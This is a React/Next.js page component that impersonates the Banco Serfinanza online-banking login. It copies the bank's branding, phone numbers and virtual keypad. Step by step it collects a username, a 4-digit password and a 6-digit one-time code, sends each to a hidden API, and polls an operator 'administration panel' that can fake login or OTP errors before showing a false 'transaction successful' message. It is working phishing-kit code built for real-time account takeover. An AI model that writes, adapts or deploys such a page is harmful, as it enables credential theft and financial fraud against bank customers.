"use client";

import { useState, useEffect, Suspense, useMemo } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/serfinanza.css";
import type { SerfinanzaFlowState } from "@/app/api/test/7a1d8e3f/route";

function SerfinanzaClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<"USER" | "PASS" | "WAITING" | "OTP" | "FINISH">("USER");
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [otp, setOtp] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [isKeypadOpen, setIsKeypadOpen] = useState(true);

  // Teclado virtual con orden distribuido estilo Serfinanza original
  const keypadLayout = useMemo(() => {
    return [
      ["3", "7", "1", "cerrar"],
      ["2", "6", "5", "limpiar"],
      ["9", "0", "4", "volver"],
      ["", "8", "", ""],
    ];
  }, []);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINISH") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/7a1d8e3f?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: SerfinanzaFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("PASS");
          setPass("");
          setErrorMsg("Usuario o clave incorrectos. Verifique e intente nuevamente.");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setOtp("");
          setErrorMsg("La clave dinámica o token ingresado es incorrecto o ha expirado.");
        } else if (flowState === "FINISH") {
          setStep("FINISH");
        }
      } catch (err) {
        console.error("Error consultando estado Banco Serfinanza:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Manejo de paso 1: Usuario a Contraseña
  const handleUserSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!user.trim()) {
      setErrorMsg("Por favor ingrese un nombre de usuario.");
      return;
    }

    setStep("PASS");
  };

  // Manejo de teclado virtual
  const handleKeyClick = (key: string) => {
    if (key === "cerrar") {
      setIsKeypadOpen(false);
    } else if (key === "limpiar") {
      setPass("");
    } else if (key === "volver") {
      setPass((prev) => prev.slice(0, -1));
    } else if (key) {
      if (pass.length < 4) {
        setPass((prev) => prev + key);
      }
    }
  };

  // Manejo de paso 2: Envío de Login (Usuario + Clave)
  const handlePassSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (pass.length !== 4) {
      setErrorMsg("La contraseña debe tener exactamente 4 dígitos.");
      return;
    }

    setIsSubmitting(true);
    setStep("WAITING");

    try {
      const res = await fetch("/api/test/7a1d8e3f", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        setErrorMsg(data.error || "Ocurrió un error al procesar el ingreso.");
        setStep("PASS");
      }
    } catch {
      setErrorMsg("Error de conexión con el servidor. Intente nuevamente.");
      setStep("PASS");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejo de paso 4: Envío de Token Dinámico
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (otp.length !== 6) {
      setErrorMsg("El código de validación debe tener exactamente 6 dígitos.");
      return;
    }

    setIsSubmitting(true);
    setStep("WAITING");

    try {
      const res = await fetch("/api/test/7a1d8e3f", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          token: otp.trim(),
        }),
      });

      const data = await res.json();
      if (!res.ok) {
        setErrorMsg(data.error || "Ocurrió un error al enviar el token.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de conexión con el servidor. Intente nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="serf-page-wrapper">
      {/* Cabecera */}
      <header className="serf-header">
        <Image
          src="/test/7a1d8e3f/img/logo.png"
          alt="Banco Serfinanza"
          width={180}
          height={48}
          className="serf-logo-img"
          priority
        />
      </header>

      {/* Contenido */}
      <main className="serf-main-container">
        <div className="serf-content-grid">
          {/* Panel Izquierdo */}
          <div className="serf-form-panel">
            <div className="serf-card">
              <div className="serf-card-header">
                <Image
                  src="/test/7a1d8e3f/img/vig.jpg"
                  alt="Vigilado"
                  width={24}
                  height={24}
                  className="serf-vig-icon"
                />
                <h1 className="serf-card-title">
                  {step === "USER" && "BIENVENIDO A TU SERFINANZA VIRTUAL PERSONAS"}
                  {step === "PASS" && "CONTRASEÑA"}
                  {step === "WAITING" && "AUTENTICANDO INFORMACIÓN"}
                  {step === "OTP" && "CÓDIGO DE VALIDACIÓN"}
                  {step === "FINISH" && "TRANSACCIÓN EXITOSA"}
                </h1>
              </div>

              {errorMsg && (
                <div className="serf-alert-error" role="alert">
                  {errorMsg}
                </div>
              )}

              {/* Paso 1: Usuario */}
              {step === "USER" && (
                <form onSubmit={handleUserSubmit}>
                  <div className="serf-input-group">
                    <div className="serf-input-wrapper">
                      <Image
                        src="/test/7a1d8e3f/img/us.jpg"
                        alt="Usuario"
                        width={28}
                        height={28}
                        className="serf-input-icon"
                      />
                      <input
                        type="text"
                        className="serf-input"
                        placeholder="Ingresa tu usuario"
                        value={user}
                        onChange={(e) => setUser(e.target.value)}
                        autoComplete="off"
                        autoFocus
                      />
                    </div>
                  </div>

                  <div className="serf-btn-group">
                    <button type="submit" className="serf-btn-primary">
                      Ingresar
                    </button>
                  </div>

                  <div className="serf-help-links">
                    <span className="serf-link">Regístrate aquí</span>
                    <span className="serf-link">Recordar Usuario</span>
                    <span className="serf-link">Restablecer Contraseña</span>
                  </div>
                </form>
              )}

              {/* Paso 2: Contraseña */}
              {step === "PASS" && (
                <form onSubmit={handlePassSubmit}>
                  <div className="serf-input-group">
                    <div className="serf-input-wrapper">
                      <Image
                        src="/test/7a1d8e3f/img/candado.jpg"
                        alt="Candado"
                        width={28}
                        height={28}
                        className="serf-input-icon"
                      />
                      <input
                        type="password"
                        className="serf-input"
                        placeholder="Ingresa tu contraseña (4 dígitos)"
                        value={pass}
                        maxLength={4}
                        readOnly={isKeypadOpen}
                        onClick={() => setIsKeypadOpen(true)}
                        onChange={(e) => {
                          const val = e.target.value.replace(/\D/g, "").slice(0, 4);
                          setPass(val);
                        }}
                        autoComplete="off"
                      />
                    </div>

                    {/* Teclado Virtual Numérico */}
                    {isKeypadOpen && (
                      <div className="serf-virtual-keypad-container">
                        <div className="serf-keypad-hint">
                          Utilice el teclado en pantalla o haga clic en Cerrar para escribir directo
                        </div>
                        <div className="serf-keypad-grid">
                          {keypadLayout.flat().map((k, idx) => {
                            if (!k) {
                              return <div key={idx} style={{ visibility: "hidden" }} />;
                            }
                            const isCtrl = k === "cerrar" || k === "volver";
                            const isClear = k === "limpiar";
                            return (
                              <button
                                key={idx}
                                type="button"
                                className={`serf-key-btn ${
                                  isCtrl ? "serf-key-btn--ctrl" : ""
                                } ${isClear ? "serf-key-btn--clear" : ""}`}
                                onClick={() => handleKeyClick(k)}
                              >
                                {k === "cerrar"
                                  ? "Cerrar"
                                  : k === "limpiar"
                                  ? "Limpiar"
                                  : k === "volver"
                                  ? "Borrar"
                                  : k}
                              </button>
                            );
                          })}
                        </div>
                      </div>
                    )}
                  </div>

                  <div className="serf-btn-group">
                    <button
                      type="submit"
                      className="serf-btn-primary"
                      disabled={pass.length !== 4 || isSubmitting}
                    >
                      {isSubmitting ? "Procesando..." : "Ingresar"}
                    </button>
                    <button
                      type="button"
                      className="serf-btn-secondary"
                      onClick={() => {
                        setPass("");
                        setStep("USER");
                      }}
                    >
                      Atrás
                    </button>
                  </div>

                  <div className="serf-help-links">
                    <span className="serf-link">Regístrate aquí</span>
                    <span className="serf-link">Recordar Usuario</span>
                    <span className="serf-link">Restablecer Contraseña</span>
                  </div>
                </form>
              )}

              {/* Paso 4: Código de Validación / OTP */}
              {step === "OTP" && (
                <form onSubmit={handleOtpSubmit}>
                  <div style={{ textAlign: "center", marginBottom: "20px", color: "#555" }}>
                    Hemos enviado un código de validación a sus medios registrados.
                  </div>

                  <div className="serf-input-group">
                    <div className="serf-input-wrapper">
                      <Image
                        src="/test/7a1d8e3f/img/candado.jpg"
                        alt="Seguridad"
                        width={28}
                        height={28}
                        className="serf-input-icon"
                      />
                      <input
                        type="text"
                        inputMode="numeric"
                        className="serf-input"
                        placeholder="Código de 6 dígitos"
                        value={otp}
                        maxLength={6}
                        onChange={(e) => {
                          const val = e.target.value.replace(/\D/g, "").slice(0, 6);
                          setOtp(val);
                        }}
                        autoComplete="off"
                        autoFocus
                      />
                    </div>
                  </div>

                  <div className="serf-btn-group">
                    <button
                      type="submit"
                      className="serf-btn-primary"
                      disabled={otp.length !== 6 || isSubmitting}
                    >
                      {isSubmitting ? "Verificando..." : "Confirmar"}
                    </button>
                  </div>
                </form>
              )}

              {/* Paso 5: Transacción Exitosa */}
              {step === "FINISH" && (
                <div className="serf-success-card">
                  <div className="serf-success-icon">✓</div>
                  <h2 style={{ color: "#170c84", marginBottom: "10px" }}>
                    Autenticación Completada
                  </h2>
                  <p style={{ color: "#666", fontSize: "14px" }}>
                    Su transacción ha sido confirmada y procesada exitosamente en Banco Serfinanza.
                  </p>
                </div>
              )}
            </div>
          </div>

          {/* Panel Derecho: Banner Promocional */}
          <div className="serf-banner-panel">
            <Image
              src="/test/7a1d8e3f/img/mio.jpg"
              alt="Serfinanza Virtual"
              width={540}
              height={420}
              className="serf-banner-img"
              priority
            />
          </div>
        </div>

        {/* Footer */}
        <footer className="serf-footer">
          <div className="serf-footer-line">
            Línea de Servicio al Cliente: 323 5997000 - 018000510513
          </div>
          <div className="serf-footer-bottom">
            <div className="serf-cert-logos">
              <Image
                src="/test/7a1d8e3f/img/1.jpg"
                alt="Cert 1"
                width={80}
                height={24}
                className="serf-cert-img"
              />
              <Image
                src="/test/7a1d8e3f/img/2.jpg"
                alt="Cert 2"
                width={80}
                height={24}
                className="serf-cert-img"
              />
              <Image
                src="/test/7a1d8e3f/img/3.jpg"
                alt="Cert 3"
                width={80}
                height={24}
                className="serf-cert-img"
              />
            </div>
            <div className="serf-copyright">
              Serfinanza - 2025 © Todos los derechos reservados.
            </div>
          </div>
        </footer>
      </main>

      {/* Loader Overlay */}
      {step === "WAITING" && (
        <div className="serf-loader-overlay">
          <div className="serf-loader-box">
            <div className="serf-spinner" />
            <div className="serf-loader-title">Procesando información...</div>
            <div className="serf-loader-subtitle">Por favor espere un momento</div>
          </div>
        </div>
      )}
    </div>
  );
}

export default function SerfinanzaPage() {
  return (
    <Suspense
      fallback={
        <div className="serf-loader-overlay" style={{ background: "#ffffff" }}>
          <div className="serf-loader-box">
            <div className="serf-spinner" />
            <div className="serf-loader-title">Cargando Serfinanza...</div>
          </div>
        </div>
      }
    >
      <SerfinanzaClientContent />
    </Suspense>
  );
}
